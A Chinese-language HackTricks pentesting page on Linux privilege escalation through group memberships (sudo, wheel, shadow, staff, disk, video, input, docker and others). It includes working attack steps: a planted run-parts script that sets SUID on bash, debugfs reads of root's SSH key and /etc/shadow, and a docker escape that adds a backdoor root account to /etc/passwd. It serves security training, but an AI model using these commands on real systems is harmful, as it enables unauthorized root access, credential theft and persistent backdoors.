# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>有趣的组 - Linux 提权

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Sudo/管理员组

### <span class="translation-source-anchor" id="pe---method-1"></span>**提权 - 方法 1**

**有时**，系统的 **/etc/sudoers** 策略（或该文件包含的文件）中会有如下条目：<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

这意味着，任何匹配其中任一条目的用户都可以通过 `sudo` 以任意目标用户身份运行任何命令（同时受策略其余部分的限制）。<sup>[[3]](#references)</sup>

如果是这种情况，要**成为 root，只需执行**：

```
sudo su
```

如果 `sudo -l` 允许以受限方式调用 `adduser`，且只需提供用户名，请检查它是否会创建一个尚不存在、与用户名同名的主组。如果有效的 sudoers 策略已授予 `%group` 相应权限，属于该组的新账户可能因此获得这些权限；在将此视为提权途径之前，请同时确认创建组的行为和组规则。创建账户会更改系统，因此请先检查策略。

### <span class="translation-source-anchor" id="pe---method-2"></span>提权 - 方法 2

查找所有 SUID 二进制文件，并检查是否存在 **Pkexec**：

```bash
find / -perm -4000 2>/dev/null
```

如果 **pkexec 是一个 SUID 二进制文件**，只有在 polkit 授权所请求的操作时，它才能以其他用户身份运行程序；仅有 SUID 位并不能保证可获得 root 权限。请检查已安装的策略和目标会话的授权，不要想当然地认为加入 **sudo** 或 **admin** 组就足够了。<sup>[[4]](#references)[[5]](#references)</sup>

对于独立的 [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt) 攻击途径，请先确认 `pkexec` 是一个由 **root 拥有且带有 SUID 位**的可执行文件。已安装的二进制文件如果没有该位，就不属于公告中描述的本地 SUID 提权方式。上游版本字符串只能作为线索：发行版可能会[将修复向后移植到较旧的软件包版本中](https://ubuntu.com/security/CVE-2021-4034)，因此在判定其存在漏洞之前，请检查已安装的软件包是否来自供应商，以及相关缓解措施。

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) 是另一种 polkit 攻击途径：它利用的是 D-Bus 授权竞态，而不是 `pkexec` 的 SUID 漏洞。请检查已安装的供应商 polkit 软件包，并确认是否存在可触达且能产生有效变更的特权 D-Bus 操作；若通过创建账户实现，还需要合适的服务（例如 AccountsService），而新组能否获得 sudo 权限则取决于有效的 sudo 策略。报告的 polkit 版本或已安装的服务本身都只能作为初步线索，尤其是供应商可能会[向后移植修复](https://access.redhat.com/security/cve/cve-2021-3560)。被动枚举不应触发该竞态。

在仍使用旧版 Local Authority 后端的发行版上，请检查其组规则：

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

相关组名和默认设置因发行版而异；只有当本地策略列出了某个组时，该组在此处才有用。<sup>[[5]](#references)</sup>

要**成为 root，可以执行**：

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

如果你尝试执行 **pkexec** 时出现此**错误**：

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

在未注册身份验证代理的 SSH 会话中，即使策略本身允许该操作，`pkexec` 也可能因这个错误而失败；polkit 将 `pkttyagent` 作为面向非桌面会话的文本身份验证代理。具体行为取决于版本和发行版，因此请核实本地策略和代理设置。据报告，受影响的 NixOS 版本有一种变通方法，需要使用**两个不同的 SSH 会话**。<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

拒绝某个帐户访问 `su` 的 ACL 只对该可执行文件生效，并不涵盖所有可执行管理员授权操作的途径。如果管理员凭据另行泄露，请检查有效的 polkit 策略是否允许通过 `systemd-run` 启动临时系统服务等独立操作， 身份验证代理接受哪种身份，以及生成的服务将使用哪种身份。[Polkit 区分以会话所有者身份进行身份验证和以管理员身份进行身份验证](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)， 而 [systemd-run 可以向系统管理器请求启动临时服务](https://systemd.io/CONTROL_GROUP_INTERFACE/)。单凭历史记录、已安装的命令或可读取的策略文件，无法证明授权有效或凭据可用；被动检查不应提交凭据或启动单元。

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Wheel 组

有时，sudoers 策略中也可能包含以下条目：

```
%wheel	ALL=(ALL:ALL) ALL
```

这意味着该条目匹配的任何用户都可以通过 `sudo` 以任意目标用户身份运行任意命令（受策略其余部分的限制）。<sup>[[3]](#references)</sup>

如果确实如此，**只需执行以下命令即可成为 root**：

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Shadow 组

在权限允许的系统上，**shadow** 组中的用户可以**读取** **/etc/shadow**；请核实目标系统上的实际权限模式和 ACL：<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

因此，请读取该文件并尝试**破解一些哈希值**。

分析哈希值时，关于锁定状态有一点需要注意：
- 包含 `!` 或 `*` 的条目通常不能用于交互式密码登录。
- `!hash` 表示密码已锁定；其余字符表示锁定前的密码字段。
- 包含 `*` 的字段不是有效的 `crypt(3)` 哈希，无法用于 UNIX 密码登录；不要据此推断此前是否设置过密码。
即使无法直接登录，这一点对帐户分类仍有帮助。<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Staff 组

**staff**：允许用户在无需 root 权限的情况下对系统进行本地修改（`/usr/local`）（请注意，`/usr/local/bin` 中的可执行文件位于任何用户的 PATH 变量中，且同名文件可能会“覆盖”`/bin` 和 `/usr/bin` 中的可执行文件）。请与更侧重监控和安全的“adm”组进行比较。<sup>[[2]](#references)[[7]](#references)</sup>

在 `PATH` 中 `/usr/local/bin` 排在 `/usr/bin` 前面的 Debian 配置中（如下例所示），未指定路径的命令会优先解析为 `/usr/local/bin` 中的副本；请确认目标系统上的实际 `PATH`。

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

如果特权进程通过可写的 `/usr/local/bin` 解析未指定路径的命令，替换该命令可能会以该进程的权限执行；测试前请确认实际路径和触发条件。

在 Ubuntu 系统上，登录时 `pam_motd` 会以 root 身份通过 `run-parts --lsbsysinit` 执行脚本；cron 作业也可能使用 `run-parts`，但这取决于发行版和具体配置。<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

在新的 SSH 登录中，`pspy`可以帮助确认目标上是否实际调用了此路径；它可以在无需 root 权限的情况下观察进程命令行。<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**利用**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>磁盘组

加入**disk**组可能会获得对块设备的原始访问权限，通常**几乎等同于 root 权限**；Debian 将其描述为基本等同于 root，但请确认目标上的实际设备权限和存储布局。<sup>[[7]](#references)</sup>

常见设备路径包括`/dev/sd*`，但 NVMe 和其他存储布局使用不同的名称。

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs`用于操作 ext2/ext3/ext4 文件系统；上文的`/root`和`/etc/shadow`等路径是已打开文件系统中的文件，而`dump`的第二个参数是在本机文件系统上的输出路径。<sup>[[8]](#references)</sup>例如， 这会将已打开文件系统中的`/tmp/asd1.txt`提取到本机文件系统的`/tmp/asd2.txt`：

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

`-w`选项会以读写方式打开文件系统，而`write`命令会将本机文件复制到已打开的文件系统中。避免在已挂载的在线文件系统上使用它，因为直接编辑可能会损坏文件系统；请尽可能使用离线映像进行操作。<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>视频组

使用`w`命令可以查看**谁已登录系统**，并且会显示类似以下内容的输出。<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

**tty1**条目表示第一个 Linux 虚拟控制台；它本身并不能证明用户就在机器旁，尤其是在容器或其他环境中。<sup>[[21]](#references)</sup>

在提供可读帧缓冲设备的系统上，加入**video**组可能会获得对该设备的访问权限。Linux 帧缓冲接口文档将`/dev/fb0`描述为可读取的内存设备，可复制该设备以获取屏幕快照；只有在存在 fbdev sysfs 属性时，`/sys/class/graphics/fb0/virtual_size`路径才可用， 因此请先检查目标。<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

如果已安装的**GIMP**版本提供原始数据导入器，请使用该导入器打开 **`screen.raw`**；不同版本和插件的支持情况及控件可能各不相同。<sup>[[22]](#references)</sup>

![磁盘组 - 视频组：要打开原始图像，可以使用 GIMP，选择 screen.raw 文件，然后选择 Raw image data 作为文件类型](<../../../images/image (463).png>)

将图像宽度和高度设为与帧缓冲几何尺寸相符；尝试可用的像素格式/图像类型，直到输出清晰可辨。<sup>[[9]](#references)</sup>

![磁盘组 - 视频组：然后将宽度和高度改为屏幕所用的尺寸，并尝试不同的图像类型（选择最清晰显示屏幕的类型）](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>输入组

在允许`input`组读取键盘事件设备的系统上，组成员可以观察来自该设备的原始按键输入。请先检查实际权限模式和 ACL：活动的本地会话可能是通过`uaccess` ACL 获得访问权限，而且仅凭组名并不能保证可以访问。<sup>[[23]](#references)[[24]](#references)</sup>

找到键盘的`eventX`处理设备，确认当前账户可以读取其设备节点，然后使用`evtest`进行简短且获授权的测试。**不要**使用`--grab`：它会独占访问权限，可能导致其他应用无法接收输入。<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY`报告的是按键代码，而不是最终文本：值`1`表示按下，`0`表示松开，`2`表示重复。这可能会泄露通过该物理键盘在另一个会话中输入的按键，包括凭据，但这本身并不等同于 root 权限。桌面合成器无法撤销对原始设备节点的访问权限。<sup>[[25]](#references)</sup>

有关更全面的身份和会话检查，请参阅[用户和会话](../user-and-session-triage.md)。

## <span class="translation-source-anchor" id="root-group"></span>root 组

加入 **root** 组并不会获得 root 的 UID，但由 `root` 所有且组用户可写的文件，仍可能值得关注，尤其是特权服务或库会使用这些文件时。在将其视为权限提升途径之前，请确认文件的实际权限以及其用途。

**检查 root 组成员可以修改哪些文件**：

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Docker 组

在标准的 rootful 安装中，加入 `docker` 组即可获得对 Docker 守护进程的 root 级访问权限。由于绑定挂载默认具有读写权限，能够控制该守护进程的用户可以将主机的 `/` 挂载到容器中并修改主机文件；这实际上等同于在主机上获得 root 权限。<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

`/etc/group`、`/etc/gshadow` 中的组成员信息可能与当前进程令牌不同步。如果用户不在 `id -nG` 的输出中，但 `newgrp docker` 执行成功，请在新 shell 中检查 `id` 显示的组，并测试 Docker 套接字是否确实可写，以及它是否连接到 rootful 守护进程。仅凭组名无法确认对主机的控制权限。对任何自动化的 `newgrp` 探测都应设置超时限制，以免密码提示导致枚举过程卡住。

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

最后，如果你不喜欢前面提到的任何建议，或者它们因某些原因不起作用（Docker API 防火墙？），也可以尝试**运行特权容器并从中逃逸**，具体说明如下：

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

如果你有权限写入 Docker 套接字，请阅读[**这篇关于如何滥用 Docker 套接字提升权限的文章**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket)。

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>lxc/lxd 组

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Adm 组

通常，**`adm` 组**的**成员**有权限**读取日志**文件，这些文件位于 _/var/log/_ 目录中。\
因此，如果你攻陷了该组中的用户，务必**查看日志**。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>backup / operator / lp / mail 组

这些组的含义因服务和发行版而异。Debian 文档将 `backup` 组用于委派备份/恢复，将 `lp` 组用于打印机守护进程，将 `mail` 组用于 `/var/mail`；因此，在将组成员资格视为权限提升途径之前，请先检查本地权限。<sup>[[7]](#references)</sup>

它们往往是**凭据探查**途径，而非直接获取 root 权限的途径：
- **backup**：可能会暴露包含配置、密钥、数据库转储或令牌的归档文件。
- **operator**：特定平台上的运维访问权限可能会泄露敏感的运行时数据。
- **lp**：打印队列或假脱机文件可能包含文档内容。
- **mail**：邮件假脱机文件可能会暴露密码重置链接、一次性密码和内部凭据。

将此处的成员身份视为高价值数据暴露发现，并通过密码/令牌重用情况进行追查。

## <span class="translation-source-anchor" id="auth-group"></span>auth 组

在 OpenBSD 上，配置 S/Key 后，`/etc/skey` 归 `root:auth` 所有，访问其中的记录需要属于 `auth` 组；YubiKey 记录存储在 `/var/db/yubikey` 中。<sup>[[16]](#references)[[17]](#references)</sup>在存在漏洞的 OpenBSD 6.6 配置中，启用 S/Key 或 YubiKey 后，具有 `auth` 权限的本地用户可以提升为 root；Qualys 记录了利用前提和攻击链，所链接的 PoC 实现了这一攻击。<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [无 GUI 会话时的 pkexec/pkttyagent 身份验证（NixOS 问题 #18012）](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups - Debian 维基](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Debian 手册页](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — polkit 参考手册](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — polkit 参考手册](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — Linux 手册页](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Debian 安全手册](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — Linux 手册页](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [帧缓冲设备 — Linux 内核文档](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Ubuntu 手册页](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Debian 手册页](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — 无特权 Linux 进程监视](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [以非 root 用户身份管理 Docker](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [运行容器 — Docker 文档](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — OpenBSD 手册页](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — OpenBSD 手册页](https://man.openbsd.org/login_yubikey.8)
- [18] [OpenBSD 中的身份验证漏洞 — Qualys 安全公告](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — 本地漏洞利用 PoC](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — Linux 手册页](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Linux 分配的设备（4.x+ 版本）](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [图像导入和导出 — GIMP 文档](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [beep 设备权限指南 — Debian 源码](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — systemd 手册](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [输入事件代码 — Linux 内核文档](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Debian 手册页](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
